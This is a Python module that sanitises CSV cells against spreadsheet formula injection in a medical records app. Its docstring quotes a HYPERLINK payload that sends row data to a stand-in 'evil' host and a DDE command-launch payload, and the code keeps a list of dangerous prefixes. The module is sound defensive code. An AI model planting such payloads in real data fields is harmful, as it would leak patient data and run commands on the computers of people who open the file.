"""
CSV injection defence for MedicalAI - Light Weight.

Every user-supplied value this app stores - patient names, allergies, medication
lists, clinic stock, free-text notes - ends up in a CSV that a clinic is
explicitly encouraged to open in a spreadsheet. That is the whole point of using
CSV: a nurse can read and correct their own data without special tooling.

It is also the vulnerability. Excel, LibreOffice and Google Sheets treat a cell
beginning with =, +, -, @, or a leading tab/carriage return as a FORMULA rather
than text. A medication field containing

    =HYPERLINK("http://evil/"&A1,"click")

exfiltrates the row when someone opens the file, and legacy Excel DDE payloads
(=cmd|'/c calc'!A1) can prompt to launch a process. The attacker does not need
access to the machine - they only need one field to reach the CSV, which for a
patient-facing tool means typing it into their own profile.

The defence is to prefix such values with a single quote on write, which
spreadsheets treat as "the rest of this cell is literal text". Because that
would otherwise corrupt the stored value, reads strip the guard back off, so a
value round-trips unchanged through the application while remaining inert in a
spreadsheet.

A value that itself starts with the guard character - a user who genuinely
types "'hello" - is guarded too (the guard is doubled up), so that decoding
can unconditionally strip exactly one leading guard character rather than
guessing whether a leading quote was ours or theirs. Without that, a value
like "'=foo" (a literal quote immediately followed by a formula character)
would come back from storage as "=foo", silently dropping a character the
user actually typed.

This is applied at the CSV boundary rather than at input time deliberately: the
data is not dangerous in Python, only in a spreadsheet, and mangling it on entry
would mean a drug legitimately named with a leading character could never be
stored correctly.
"""

# Characters that make a spreadsheet interpret a cell as a formula. The tab and
# carriage return matter because Excel strips leading whitespace before deciding,
# so "\t=1+1" is still evaluated.
DANGEROUS_PREFIXES = ("=", "+", "-", "@", "\t", "\r")

GUARD = "'"


def sanitize_cell(value):
    """Make one value inert in a spreadsheet, preserving it as text.

    Returns the value unchanged unless it would be read as a formula, or
    already starts with the guard character itself (see module docstring).
    """
    if value is None:
        return ""
    text = value if isinstance(value, str) else str(value)
    if text.startswith(DANGEROUS_PREFIXES) or text.startswith(GUARD):
        return GUARD + text
    return text


def desanitize_cell(value):
    """Reverse sanitize_cell, so stored values round-trip exactly.

    sanitize_cell guarantees it added a guard character whenever one needs
    removing, so this can always strip exactly one leading guard rather than
    inspecting what follows it - that inspection was the source of the
    "'=foo" round-trip bug this replaced.
    """
    if not isinstance(value, str) or not value.startswith(GUARD):
        return value
    return value[1:]


def sanitize_row(row):
    """Apply sanitize_cell across a dict of CSV values."""
    return {key: sanitize_cell(val) for key, val in row.items()}


def desanitize_row(row):
    """Apply desanitize_cell across a dict read back from CSV."""
    return {key: desanitize_cell(val) for key, val in row.items()}


def is_dangerous(value):
    """True if `value` would be evaluated as a formula by a spreadsheet."""
    return isinstance(value, str) and value.startswith(DANGEROUS_PREFIXES)
